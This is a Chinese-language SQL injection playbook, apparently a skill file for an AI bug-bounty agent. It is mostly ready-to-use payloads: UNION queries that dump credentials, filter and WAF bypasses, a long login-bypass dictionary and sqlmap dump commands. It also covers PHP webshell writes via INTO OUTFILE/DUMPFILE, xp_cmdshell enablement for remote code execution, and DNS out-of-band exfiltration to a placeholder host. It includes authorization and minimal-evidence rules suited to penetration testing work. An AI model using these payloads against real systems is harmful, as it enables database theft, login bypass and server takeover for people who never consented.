# SQL 注入（SQLi）

> 把「数据」提升为「SQL 指令」。能拖库 / 读 admin hash 的 SQLi → 高，DBA 权限或 RCE 升级 → 严重。Bug Bounty 中 SQLi 长期霸榜高赏金（Starbucks/Valve 均出现过数万美元级 SQLi）。

**取材来源**：[MyuriKanao/src-hunter-skill](https://github.com/MyuriKanao/src-hunter-skill)（27,732 WooYun 案例提炼）、[elementalsouls/Claude-BugHunter](https://github.com/elementalsouls/Claude-BugHunter)、[SnailSploit/Claude-Red](https://github.com/SnailSploit/Claude-Red)；权威公开源 PayloadsAllTheThings / PortSwigger / HackTricks。

---

## 1. 触发信号

- 用户输入进入 SQL 查询：登录框、搜索框、列表/详情页 `?id=`、排序/筛选参数
- 报错回显数据库信息（`You have an error in your SQL syntax` / `ORA-00942` / `Microsoft OLE DB`）
- 参数加减引号后页面/响应长度/时间出现可复现差异

## 2. 高频入口点

**高频危险参数名**（WooYun 27,732 案例统计，见本地 src-hunter sqli.md §2.1）：

| 类别 | 参数 |
|---|---|
| 数字 ID | `id` `sort_id` `stid` `fid` `hotelid` `page` |
| 认证 | `username` `password` `userpwd` |
| 业务 | `name` `type` `action` `keyword` |
| ASP.NET 特有 | `__viewstate` `__eventvalidation` `__eventargument` `__eventtarget` |

**注入向量分布**（本地 src-hunter WooYun 27,732 案例统计，非官方数据）：登录框 66% / 搜索框 64% / POST 表单 60% / HTTP Header 26%（`User-Agent` `Referer` `X-Forwarded-For`）/ GET 24% / Cookie 12%。

**后端类型快表**：

| 后缀 | 数据库 | 报错关键字 |
|---|---|---|
| `.php` | MySQL | `You have an error in your SQL syntax` |
| `.aspx` | MSSQL/Oracle | `Unclosed quotation mark` / `Microsoft OLE DB` |
| `.asp` | Access/MSSQL | `Microsoft JET Database Engine` |
| `.jsp/.do/.action` | Oracle/MySQL | `ORA-00942` / `SQL exception` |

## 3. 探测顺序（从最无害 → 最有杀伤力）

1. **确认注入点**：`id=1'` `id=1"` `id=1)` 看是否报错/异常；`id=1 AND 1=1`（正常）vs `id=1 AND 1=2`（异常）确认布尔差异；数字型用 `id=2-1` 应等于 `id=1`。
   - ⚠️ **字面引号无报错 ≠ 不可注入**：必须**同时测 HTML 实体形式** `&#39;` / `&#x27;`（**命名实体 `&apos;` 实测常不被解码，勿据其失败下结论**）。若应用"先转义、后实体解码"，字面 `'` 会被转义而实体形式生效（2026-10 实战命中，详见 `encoding-charset-boundary.md` §4.4）。
   - 同理：若应用"剥离 `=`"或"删关键词"，用 `&#61;`、`seleselectct`（双写）、`From`（大写）、`||`（替 `or`）等**等价形式**再测一遍，再下负向结论。
2. **数据库指纹**：`SELECT @@version` / `version()` / `db_name()`；延时函数 `sleep(5)` / `WAITFOR DELAY` / `pg_sleep(5)`。
3. **选技术**：有回显 → 联合查询；有报错 → 报错注入；无回显无报错 → 布尔/时间盲注。
4. **拿最小证据**（3 条样本即止，不 dump 全库）：`version()` + `database()` + 一行 admin 用户名（脱敏）。
5. **评估升级**（仅授权允许时）：FILE 权限读文件 → outfile 写 shell → xp_cmdshell RCE。

## 4. Payload 区（每条标注出处）

### 4.1 基础探测 `[PortSwigger / HackTricks]`

```sql
id=1'                      -- 单引号报错？
id=1"                      -- 双引号
id=1)                      -- 括号
id=1 AND 1=1               -- 正常
id=1 AND 1=2               -- 异常 → 布尔盲
id=1 AND sleep(5)          -- 延时 5s → 时间盲
id=2-1                     -- 数字型验证
```

### 4.2 联合查询（有回显）`[PayloadsAllTheThings]`

```sql
id=1 ORDER BY 1--  ...  ORDER BY N--   -- 报错时 N-1 为列数
id=-1 UNION SELECT 1,2,3,4,5--          -- 定位回显列
id=-1 UNION SELECT 1,database(),version(),user(),5--
id=-1 UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--
id=-1 UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users--
```

### 4.3 报错注入（有报错回显）`[本地 src-hunter]`

```sql
-- MySQL extractvalue / updatexml
id=1 AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))
id=1 AND updatexml(1,concat(0x7e,(SELECT @@version),0x7e),1)
-- MSSQL CONVERT
id=1 AND 1=CONVERT(INT,(SELECT @@version))
```

**报错通道选型：`extractvalue` / `updatexml` / `GTID_SUBSET`** `[本 skill 自研，2026-10 实战沉淀]`

三者在**同一注入点、同一目标（MySQL 8.0.22）**上的实测结果：

| 函数 | 本次实测 | 说明 |
|---|---|---|
| `extractvalue` | ✅ **可用** | 回显 `XPATH syntax error: '~8.0.22-30'`。**常见误解是"8.0 已移除"，实测仍可用** |
| `updatexml` | ❌ 被**应用层过滤器**打断 | 该目标过滤器把 `xml` 改写成 `xm<x>l` → 变成 `updatexm<x>l` → 报 `Unknown column 'updatexm'`。**是过滤器问题，不是数据库问题** |
| `GTID_SUBSET` | ✅ 可用 | 回显 `Malformed GTID set specification '...'`。**不依赖 `xml` 关键词**，适合打会拦 `xml` 的过滤器 |

```sql
-- extractvalue（首选，MySQL 8.0 实测可用）
x'||extractvalue(1,concat(0x7e,version())))-- -      -- 注：末尾多一个 )，见下「括号配平」
-- GTID_SUBSET（过滤器拦 xml/extractvalue 时改用）
x'||GTID_SUBSET(version(),1))-- -
x'||GTID_SUBSET(schema(),1))-- -
x'||GTID_SUBSET((select user()),1))-- -
x'||GTID_SUBSET((select table_name From Mysql.innodb_table_stats limit 0,1),1))-- -
x'||GTID_SUBSET((select group_concat(id,title) From (select id,title From tbl limit 0,2) t2),1))-- -
```

> **提交形态**：上面写 `x'` 是**解码后**的等价 SQL。本次目标字面 `'` 会被 `addslashes` 正确转义（照抄字面形式只会看到"无报错"），实际发送的是 **`x&#39;||extractvalue(...)`** —— 见 `encoding-charset-boundary.md` §4.4。

**⚠️ 括号配平（实测踩过的坑）**：注入点**可能带一层外层括号**（本次是 `and (t.title like '%<skey>%')`），此时 payload 的 `--` 注释会**把末尾的 `)` 一起注释掉** → 必须**自己多补一个 `)`** 闭合外层。**判据**：报 `You have an error in your SQL syntax ... near ''`（末尾空）而非预期的函数报错，就说明括号没配平。
- ❌ `...||extractvalue(1,version())-- -` → 外层 `(` 未闭合 → `You have an error in your SQL syntax ... near ''`
- ✅ `...||extractvalue(1,version()))-- -` → 正常回显

> **要点**：`GTID_SUBSET` 用 **`||` 拼接**替代 `AND`/`OR`、用 **`like`** 替代 `=` —— 这几个词是自研黑名单的高频目标；而子查询仍要用 `select`/`from`，靠 **`From` 首字母大写**绕"删除 from"、**`seleselectct` 双写**绕"删除 select"（过滤器删掉一个 `select` 后剩回 `select`）。
> 报错长度有限，**大结果集要用 `limit` 逐行取**。
> **若字面单引号被正确转义、无报错** → 换 HTML 实体形式 `&#39;` 再测（转义/解码顺序颠倒）→ `encoding-charset-boundary.md` §4.4。

### 4.4 布尔 / 时间盲注 `[PortSwigger]`

```sql
-- 布尔逐字符（二分）
id=1 AND ASCII(SUBSTRING((SELECT database()),1,1))>100
-- 时间盲
id=1 AND IF(1=1,sleep(5),0)                 -- MySQL
id=1; WAITFOR DELAY '0:0:5'--               -- MSSQL
id=1 AND dbms_pipe.receive_message('a',5)=1 -- Oracle
id=1 AND pg_sleep(5)                        -- PostgreSQL
```

### 4.5 各数据库利用链（节选）`[本地 src-hunter]`

**MySQL**：`union select 1,load_file('/etc/passwd'),3--`（FILE 读文件）；`union select 1,'<?php @system($_POST[c]);?>',3 into outfile '/var/www/html/shell.php'--`（写 shell，需 FILE+路径已知）。

**MSSQL**：`; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC master..xp_cmdshell 'whoami'--`（sa 权限 RCE）。

**MSSQL union 系统表枚举链**（有 union 回显时逐步换表；来源：HTB-StreamIO）：

```sql
enil' union select 1,name,3,4,5,6 from master..sysdatabases -- -              -- 全库清单
enil' union select 1,(select DB_NAME()),3,4,5,6 from master..sysdatabases -- -  -- 当前库名
enil' union select 1,name,id,4,5,6 from <库>..sysobjects where xtype='U' -- -  -- 用户表 + id
enil' union select 1,name,id,4,5,6 from <库>..syscolumns where id in (<上一步id>) -- -  -- 列
enil' union select 1,concat(username,':',password),id,4,5,6 from users -- -    -- 拼接拖凭据（样本纪律同 §5）
```

**MSSQL 进库后权限自查链**（拿到 SQL 凭据直连场景，非注入点；来源：SQL 注入精要）：

```sql
SELECT SYSTEM_USER,SUSER_NAME(),CURRENT_USER;   -- 服务器级登录名 / 安全上下文 / 数据库用户身份，三者可不同，以低者为准
SELECT IS_SRVROLEMEMBER('sysadmin');             -- 1=sysadmin，0=否（决定 xp_cmdshell 等利用面）
```

**MSSQL OOB / DNS 外带**（无回显时用 UNC 路径触发目标主动发起连接；来源：SQL 注入精要）：

```sql
?vulnerableParam=1; DECLARE @q varchar(1024); SET @q = '\\'+({INJECT})+'.yourhost.com\test.txt'; EXEC master..xp_dirtree @q
SELECT * FROM OPENROWSET('SQLOLEDB', ({INJECT})+'.yourhost.com';'sa';'pwd', 'SELECT 1')
```

**SQLi 写 webshell 的 DUMPFILE 变体**（与 outfile 并列；DUMPFILE 不转义换行、写二进制更稳，写入带 GET 参数的马；来源：Credit Card Scammers Writeup）：`SELECT "<?php passthru($_GET['cmd']); ?>" INTO DUMPFILE '/var/www/html/shell.php'` → `shell.php?cmd=pwd`。

**NoSQL（MongoDB）**：`{"username": {"$ne": ""}, "password": {"$ne": ""}}` 认证绕过；`{"username": {"$regex": "^a"}}` 盲注逐字符 `[HackTricks]`。

### 4.6 Bypass 矩阵 `[本地 src-hunter §4]`

| 维度 | 手法 |
|---|---|
| 关键字 | `UnIoN SeLeCt` 大小写 / `un/**/ion sel/**/ect` / `/*!50000union*//*!50000select*/`（MySQL 内联注释）|
| 空格 | `/**/` / `%09` / `%0a` / 括号 |
| 引号 | `0x...` 十六进制 / `char()` / `%df%27`（GBK 宽字节）|
| 等号 | `LIKE` / `REGEXP` / `IN(1)` / `BETWEEN` |
| 函数 | `mid()/substr()/substring()/left()` 互换 |
| 注释 | `--` / `#` / `/**/` / `;%00` |
| 入口换 | Header / Cookie / `X-Forwarded-For` 注入 |
| 真值恒等表达式（IDS 语义等价族，来源：SQL 注入精要） | `' OR 'john' = 'john'` / `' OR 'microsoft' = 'micro'+'soft'` / `' OR 'movies' = N'movies'` / `' OR 'software' like 'soft%'` / `' OR 'whatever' IN ('whatever')` / `' OR 5 BETWEEN 1 AND 7` / 拼接拆分 `'; EXEC ('SEL' + 'ECT US' + 'ER')` |
| 黑名单拦 `or 1=1`（LIKE 模糊查询上下文） | `e' and 1=1 -- -`——查询变 `... where film like '%e' and 1=1 -- -%'`，用 `and` 替 `or`、靠注释截断尾部引号（来源：HTB-StreamIO） |

### 4.7 登录框万能密码（全量字典）`[本地 src-vuln-hunter auth-bypass-payloads]`

**首选高命中（按序试，注释符按库换 `--` / `#` / `/*`）**：

```text
'=0                     # 非整型字段传 0，使 false=false 恒真，实战最灵
'or 1=1--
'or 1=1#
'or 1=1/*
admin'#
admin' or '1'='1
admin' or '1'='1'#
admin' or '1'='1'/*
admin') or ('1'='1
admin') or ('1'='1'#
'or' '1'='1
') or ('a'='a
"or "a"="a
"or 1=1--
```

**全量字典（单引号 / 双引号 / 括号三种闭合都要覆盖）**：

```text
'or 1=1/*
"or "a"="a
"or 1=1--
"or"="
"or"="a'='a
"or1=1--
"or=or"
''or'='or'
') or ('a'='a
'.).or.('.a.'='.a
'or 1=1
'or 1=1--
'or"="a'='a
'or' '1'='1
'or''='
'or''=''or''='
'or'='1'
'or'='or'
'or.'a.'='a
'or1=1--
1'or'1'='1
a'or' 1=1--
a'or'1=1--
or 'a'='a'
or 1=1--
or1=1--
or 1=1
or 1=1#
or 1=1/*
admin" or "1"="1
admin" or 1=1
admin" or 1=1#
admin" or 1=1/*
admin") or ("1"="1
admin") or ("1"="1"#
admin") or "1"="1
admin' --
admin' #
admin'/*
admin' or '1'='1
admin' or '1'='1'#
admin' or '1'='1'/*
admin'or 1=1 or ''='
admin' or 1=1
admin' or 1=1#
admin' or 1=1/*
admin') or ('1'='1
admin') or ('1'='1'#
admin') or ('1'='1'/*
admin') or '1'='1
admin') or '1'='1'#
admin') or '1'='1'/*
```

**纪律**：

- `or` 永真条件**只用在查询型接口**。同样的串打进 `update`/`delete` 会改/删全表——先判请求语义，判不了就不发。
- 注释符会吃掉语句尾部的 `where` 限制（放大影响面）；**命中一次即停**，不要在同一接口反复换注释符试。
- 命中判据是「登上去了，且能看到只有该账号可见的内容」，不是「返回 200」。200 但仍停在登录页 = 未命中。
- 命中后按最小证明处理：截图登录后页面 + 一个只读接口，**不做写操作**，立即报告。

## 5. 工具用法

```bash
# sqlmap（手工确认后扩大覆盖）
sqlmap -u "https://target/page.php?id=1" --batch
sqlmap -r request.txt --batch                 # 用 Burp 保存的请求
sqlmap -u "..." --dbs                         # 列库
sqlmap -u "..." -D db -T users -C "username,password" --dump --start 1 --stop 3
sqlmap -u "..." --tamper=between,space2comment,charencode   # WAF 绕过
sqlmap -u "..." --technique=B --time-sec=10   # 仅布尔/时间盲，降速
```

**--level / --risk 逐级语义**（怀疑注入点不在 GET/POST 参数时逐级加深；来源：SQL 注入精要）：

| 级别 | --level 测试范围 | --risk 加入的攻击 |
|---|---|---|
| 1 | 基础参数（快速扫描默认） | 仅 SELECT 类测试，不修改数据 |
| 2 | + Cookie | + 基于时间的盲注 |
| 3 | + HTTP 请求头 | + OR 型注入 |
| 4 | + Host 头，更复杂编码 | |
| 5 | 全部 HTTP 头 | |

原文示例：`sudo sqlmap -u "http://10.10.10.15/login" --dbs --level 3 --batch`。

> 纪律：`--threads=1 --delay=1` 降速；`--start 1 --stop 3` 只取样本；`--os-shell` 仅授权场景。

## 6. 证据要求

**「已确认」必须满足**：同参数 `sleep(5)` 稳定 5s 延时 + `sleep(0)` 0s，≥5 次可复现；或报错回显数据库信息；或 UNION 回显数据。保存完整 HTTP 请求/响应 + 截图 + 计时数据。

**PoC 模板**：

```http
GET /api/search?keyword=test' AND (SELECT SLEEP(5))-- - HTTP/1.1
Host: target.com
→ 响应时间：5.23s（5/5 复现：5.21/5.18/5.31/5.22/5.19s）
GET /api/search?keyword=test' AND (SELECT SLEEP(0))-- - HTTP/1.1
→ 响应时间：0.09s
```

**CVSS 参考**：未授权可拖库 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N = 9.1`；仅时间盲 `C:L = 5.3`；SQLi→RCE `= 9.8`。

## 7. 合规边界 / 不要做的事

- **禁**：dump 全表。`--start 1 --stop 3` 取 3 条样本即可。
- **禁**：实际 outfile 写文件 / `xp_cmdshell` 执行命令——「证明能」即可。
- **禁**：堆叠 `DROP` / `DELETE` / `UPDATE`，仅 `SELECT`。
- **禁**：用读到的 hash 离线破解后实际登录目标后台。
- **脱敏**：报告中的 admin 密码 hash 只写前 8 字符 + sha256；PII 只留前 2 + 后 2 字符。
